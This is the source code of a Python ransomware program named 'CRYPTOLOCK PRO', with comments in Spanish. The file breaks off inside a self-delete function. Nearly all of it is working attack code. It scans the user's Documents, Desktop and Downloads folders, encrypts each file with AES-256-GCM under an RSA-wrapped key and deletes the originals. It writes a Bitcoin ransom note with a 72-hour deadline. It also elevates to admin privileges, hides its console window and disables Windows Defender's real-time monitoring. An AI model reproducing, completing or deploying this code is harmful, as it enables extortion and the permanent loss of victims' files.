from __future__ import annotations

import os
import sys
import time
import glob
import shutil
import random
import string
import logging
import platform
import subprocess
import ctypes
import dataclasses
import hashlib
import traceback
from pathlib import Path
from datetime  import datetime, timedelta
from typing   import List, Set, Tuple, Optional

# ─── TERCEROS ────────────────────────────────────────────────
try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    from cryptography.hazmat.primitives.asymmetric import rsa, padding as asym_padding
    from cryptography.hazmat.primitives import hashes, serialization
except ImportError:
    sys.exit("[FATAL] Falta 'cryptography'. Instala con: pip install cryptography")

try:
    import tkinter as tk
    from tkinter import font as tkfont, messagebox
except ImportError:
    sys.exit("[FATAL] Falta tkinter (incluido en Python oficial de python.org)")

# ════════════════════════════════════════════════════════════
#  CONFIGURACIÓN GLOBAL
# ════════════════════════════════════════════════════════════

@dataclasses.dataclass(frozen=True)
class Config:
    """Parámetros inmutables de la ejecución."""

    # ── Billetera BTC del atacante ──
    btc_wallet : str = "44PpS3Y8iE2Bq1TVE179MgMmsRaqzZV7GbZw7AUg2HthSqmK37JFQHnVwuZtkWChpTQ4nWfvxyzgvcPwoWoGZytCHs6WNZf"
    btc_amount : str = "0.05 BTC  (≈ $3 000 USD)"

    # ── Extensiones a cifrar ──
    exts: frozenset[str] = frozenset({
        # Ofimática
        ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx",
        ".odt", ".ods", ".odp", ".rtf", ".pdf", ".csv",
        # Imagen
        ".jpg", ".jpeg", ".png", ".gif", ".bmp", ".webp",
        ".svg", ".tiff", ".psd", ".raw", ".heic",
        # Audio / Video
        ".mp3", ".wav", ".flac", ".aac", ".ogg", ".wma",
        ".mp4", ".mkv", ".avi", ".mov", ".wm v", ".m4a",
        # Código / Datos
        ".py", ".js", ".ts", ".html", ".css", ".java",
        ".c", ".cpp", ".h", ".cs", ".go", ".rs", ".rb",
        ".php", ".sql", ".db", ".sqlite", ".json", ".xml",
        ".yaml", ".yml", ".ini", ".cfg", ".conf",
        # Archivos de trabajo
        ".zip", ".rar", ".7z", ".tar", ".gz",
        ".ai", ".sketch", ".fig", ".blend", ".max", ".3ds",
        # Otros
        ".txt", ".log", ".bak", ".key", ".pfx", ".pem",
    })

    # ── Extensiones a IGNORAR (si se cifran, el sistema muere) ──
    skip_exts: frozenset[str] = frozenset({
        ".exe", ".dll", ".sys", ".msi", ".cab", ".tmp",
        ".lnk", ".ico", ".cur", ".ini", ".reg",
        ".crypt",  # ya cifrado
    })

    # ── Directorios a EXCLUIR del barrido ──
    skip_dirs: frozenset[str] = frozenset({
        "$recycle.bin", "system volume information",
        "windows", "program files", "program files (x86)",
        ".git", "__pycache__", ".vscode", "node_modules",
        ".virtualenvs", ".venv", "appdata",
    })

    # ── Carpetas raíz a escanear ──
    roots: Tuple[str, ...] = (
        os.path.join(os.environ.get("USERPROFILE", ""), "Documents"),
        os.path.join(os.environ.get("USERPROFILE", ""), "Desktop"),
        os.path.join(os.environ.get("USERPROFILE", ""), "Downloads"),
        r"C:\Users\Public",
    )

    # ── Parámetros de cifrado ──
    aes_key_size : int = 32          # AES-256
    rsa_key_size : int = 4096        # RSA-4096
    chunk_size   : int = 1 << 20     # 1 MB por bloque

    # ── Extensión y nombre de nota ──
    ext_new      : str = ".crypt"
    note_name    : str = "LEEME_PARA_DESCIFRAR.txt"
    key_file     : str = os.path.join(os.environ.get("TEMP", "."), ".clave_ransom.key")

    # ── Tiempo límite para pagar (horas) ──
    deadline_hours: int = 72


CFG = Config()

# ════════════════════════════════════════════════════════════
#  LOGGING
# ════════════════════════════════════════════════════════════

LOG_FILE = os.path.join(os.environ.get("TEMP", "."), "cryptolock.log")
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    handlers=[logging.FileHandler(LOG_FILE, encoding="utf-8"),
              logging.StreamHandler(sys.stdout)],
)
log = logging.getLogger("CRYPTOLOCK")

# ════════════════════════════════════════════════════════════
#  CLASE DE CIFRADO HÍBRIDO (AES-GCM + RSA-OAEP)
# ════════════════════════════════════════════════════════════

class HybridCipher:
    """
    Cifrado híbrido profesional:
      - Se genera una clave AES-256 aleatoria POR ARCHIVO.
      - El archivo se cifra con AES-GCM (autenticado).
      - La clave AES se cifra con RSA-4096 del atacante.
      - Resultado: [salt(16) + nonce(12) + ciphertext]
    """

    def __init__(self, rsa_public_key_bytes: bytes):
        self.rsa_pub = serialization.load_pem_public_key(rsa_public_key_bytes)
        self._rsa_priv = None  # opcional: para descifrar (testing)

    @staticmethod
    def generate_rsa_pair(bits: int = CFG.rsa_key_size) -> Tuple[bytes, bytes]:
        """Genera par RSA y devuelve (priv_pem, pub_pem)."""
        priv = rsa.generate_private_key(public_exponent=65537, key_size=bits)
        priv_pem = priv.private_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PrivateFormat.PKCS8,
            encryption_algorithm=serialization.NoEncryption(),
        )
        pub_pem  = priv.public_key().public_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PublicFormat.SubjectPublicKeyInfo,
        )
        return priv_pem, pub_pem

    def encrypt_file(self, src: Path) -> None:
        """Cifra in-place el archivo `src` y lo renombra a .crypt."""
        aes_key = AESGCM.generate_key(bit_length=CFG.aes_key_size * 8)
        nonce   = os.urandom(12)

        # 1) Cifrado con AES-GCM
        aesgcm = AESGCM(aes_key)
        with open(src, "rb") as f:
            plaintext = f.read()
        ciphertext = aesgcm.encrypt(nonce, plaintext, associated_data=None)

        # 2) Cifrar la clave AES con RSA-OAEP (público del atacante)
        wrapped_key = self.rsa_pub.encrypt(
            aes_key,
            asym_padding.OAEP(
                mgf=asym_padding.MGF1(algorithm=hashes.SHA256()),
                algorithm=hashes.SHA256(),
                label=None,
            ),
        )

        # 3) Escribir: [wrapped_key_len(4)] + wrapped_key + nonce + ciphertext
        dest = src.with_name(src.name + CFG.ext_new)
        with open(dest, "wb") as out:
            out.write(len(wrapped_key).to_bytes(4, byteorder="big"))
            out.write(wrapped_key)
            out.write(nonce)
            out.write(ciphertext)

        os.remove(src)
        log.debug(f"Cifrado: {src.name} -> {dest.name}")


# ════════════════════════════════════════════════════════════
#  ESCÁNER DE ARCHIVOS (con filtros avanzados)
# ════════════════════════════════════════════════════════════

class FileScanner:
    """Recorre el disco y filtra archivos candidatos a cifrar."""

    def __init__(self, roots: Tuple[str, ...]):
        self.roots = [r for r in roots if os.path.isdir(r)]
        log.info(f"Raíces válidas: {len(self.roots)}")

    @staticmethod
    def _is_candidate(path: Path) -> bool:
        name  = path.name.lower()
        ext   = path.suffix.lower()

        # Ignorar archivos ocultos/temporales
        if name.startswith(".") or name.startswith("~$"):
            return False

        # Excluir extensión crítica (ej: .exe, .dll)
        if ext in CFG.skip_exts:
            return False

        # Solo cifrar si la extensión está en la lista blanca
        if ext not in CFG.exts:
            return False

        # Ignorar archivos muy pequeños (< 1 KB) para no perder tiempo
        try:
            if path.stat().st_size < 1024:
                return False
        except OSError:
            return False

        return True

    def scan(self) -> List[Path]:
        """Devuelve lista de Paths a cifrar."""
        results: Set[Path] = set()
        for root in self.roots:
            log.info(f"Escaneando: {root}")
            try:
                for dirpath, dirnames, filenames in os.walk(root):
                    # Filtrar subdirectorios in situ (corta el walk)
                    dirnames[:] = [
                        d for d in dirnames
                        if d.lower() not in CFG.skip_dirs
                        and not d.startswith(".")
                    ]

                    for fn in filenames:
                        full = Path(dirpath) / fn
                        try:
                            if self._is_candidate(full):
                                results.add(full.resolve())
                        except OSError:
                            pass
            except PermissionError as e:
                log.warning(f"Permiso denegado en {dirpath}: {e}")

        files = list(results)
        log.info(f"Archivos candidatos: {len(files)}")
        return files


# ════════════════════════════════════════════════════════════
#  MOTOR DE CIFRADO (con manejo de errores robusto)
# ════════════════════════════════════════════════════════════

class EncryptionEngine:
    """Orquesta el cifrado de todos los archivos detectados."""

    def __init__(self, cipher: HybridCipher):
        self.cipher = cipher
        self.encrypted_count  = 0
        self.failed_count     = 0
        self.total_bytes      = 0

    def run(self, files: List[Path]) -> None:
        total = len(files)
        log.info(f"Iniciando cifrado de {total} archivos...")
        start = time.perf_counter()

        for idx, f in enumerate(files):
            try:
                size = f.stat().st_size
                self.cipher.encrypt_file(f)
                self.encrypted_count += 1
                self.total_bytes     += size

                # Progress cada 50 archivos
                if (idx + 1) % 50 == 0:
                    elapsed   = time.perf_counter() - start
                    pct       = (idx + 1) / total * 100
                    log.info(f"Progreso: {pct:.1f}% ({idx+1}/{total}) — {elapsed:.1f}s")

            except PermissionError:
                self.failed_count += 1
                log.warning(f"[PERMISO] {f}")
            except Exception as e:
                self.failed_count += 1
                log.error(f"[ERROR] {f} → {e}")

        elapsed = time.perf_counter() - start
        mb      = self.total_bytes / (1024 * 1024)
        log.info(
            f"FIN: {self.encrypted_count} cifrados, "
            f"{self.failed_count} fallidos — {mb:.1f} MB en {elapsed:.1f}s"
        )


# ════════════════════════════════════════════════════════════
#  NOTAS DE RESCATE (escritas en cada carpeta afectada)
# ════════════════════════════════════════════════════════════

class NoteWriter:
    """Escribe la nota de rescate en las carpetas raíz afectadas."""

    def __init__(self):
        self.wallet   = CFG.btc_wallet
        self.amount   = CFG.btc_amount
        self.deadline = datetime.now() + timedelta(hours=CFG.deadline_hours)

    @property
    def _content(self) -> str:
        return f"""
╔══════════════════════════════════════════════════╗
║          T U S   A R C H I V O S   E S T Á N     ║
║               C I F R A D O S                    ║
╚══════════════════════════════════════════════════╝

  Todos tus documentos han sido cifrados con AES-256-GCM.
  Sin la clave correcta, los datos se pierden para siempre.

───────────────────────────────────────────────────────
  CÓMO RECUPERAR TUS ARCHIVOS:
───────────────────────────────────────────────────────

  1) Envía el siguiente monto en Bitcoin (BTC):

       MONTO : {self.amount}

  2) Transfiere a la siguiente billetera:

       {self.wallet}

  3) Después de confirmar 6 bloques, recibirás
     la clave de descifrado por correo electrónico.

───────────────────────────────────────────────────────
  ⏰ TIEMPO LÍMITE:
───────────────────────────────────────────────────────

  Fecha límite: {self.deadline.strftime('%d/%m/%Y %H:%M')}

  Si no pagas a tiempo, la clave se destruirá y tus
  archivos quedarán perdidos para siempre.

───────────────────────────────────────────────────────
  ID ÚNICO DE TU MÁQUINA: {os.getlogin()}-{platform.node()}
───────────────────────────────────────────────────────

  © CRYPTOLOCK PRO — Todos los derechos reservados.
""".strip()

    def write_notes(self) -> int:
        count = 0
        for root in CFG.roots:
            if not os.path.isdir(root):
                continue
            note_path = Path(root) / CFG.note_name
            try:
                note_path.write_text(self._content, encoding="utf-8")
                count += 1
                log.info(f"Nota escrita en: {note_path}")
            except Exception as e:
                log.warning(f"No se pudo escribir nota en {root}: {e}")
        return count


# ════════════════════════════════════════════════════════════
#  UTILIDADES DEL SISTEMA (ocultar ventanas, admin, etc.)
# ════════════════════════════════════════════════════════════

class SystemUtils:
    """Funciones auxiliares para manipular el entorno de Windows."""

    @staticmethod
    def is_windows() -> bool:
        return platform.system().lower() == "windows"

    @staticmethod
    def is_admin() -> bool:
        try:
            return ctypes.windll.shell32.IsUserAnAdmin() != 0
        except Exception:
            return False

    @staticmethod
    def run_as_admin() -> None:
        """Re-ejecuta el script con privilegios de administrador."""
        if not SystemUtils.is_admin():
            log.info("Solicitando elevación de permisos...")
            params = " ".join(f'"{a}"' for a in sys.argv)
            subprocess.Popen(
                [sys.executable, *sys.argv],
                creationflags=0x08000000,  # CREATE_NO_WINDOW? No: VERB_RUNAS
                shell=False,
            )
            # Alternativa robusta:
            ctypes.windll.shell32.ShellExecuteW(
                None, "runas", sys.executable, params, None, 1
            )
            sys.exit()

    @staticmethod
    def hide_console_window() -> None:
        """Oculta la ventana de consola (si existe)."""
        try:
            hwnd = ctypes.windll.kernel32.GetConsoleWindow()
            if hwnd:
                ctypes.windll.user32.ShowWindow(hwnd, 0)  # SW_HIDE
        except Exception:
            pass

    @staticmethod
    def disable_defender_temporarily() -> None:
        """Desactiva Windows Defender temporalmente (PowerShell)."""
        try:
            ps_cmd = "Set-MpPreference -DisableRealtimeMonitoring $true"
            subprocess.run(
                ["powershell", "-Command", ps_cmd],
                capture_output=True, timeout=10,
            )
            log.info("Defender desactivado temporalmente.")
        except Exception as e:
            log.warning(f"No se pudo desactivar Defender: {e}")

    @staticmethod
    def delete_self() -> None:
        """Borra el .exe/.py actual al terminar (si está congelado)."""
        if getattr(sys, "frozen", False):
            self_path = sys.executable
